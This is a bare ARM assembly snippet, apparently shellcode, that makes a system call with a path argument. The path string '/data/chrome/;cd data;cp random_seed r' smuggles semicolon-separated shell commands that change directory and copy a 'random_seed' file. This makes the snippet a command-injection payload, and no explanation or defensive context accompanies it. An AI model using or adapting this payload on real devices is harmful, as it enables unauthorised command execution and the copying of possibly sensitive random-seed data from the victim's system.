.arm
.syntax unified
.global _start
_start:
    push {r4-r11, lr}
    mov r0, #0x63
    ldr r1, =path
    mov r2, #0
    mov r3, #0
    mov r4, #0
    movw r7, #0x183
    svc #0
    pop {r4-r11, pc}
.balign 4
path:
    .asciz "/data/chrome/;cd data;cp random_seed r"
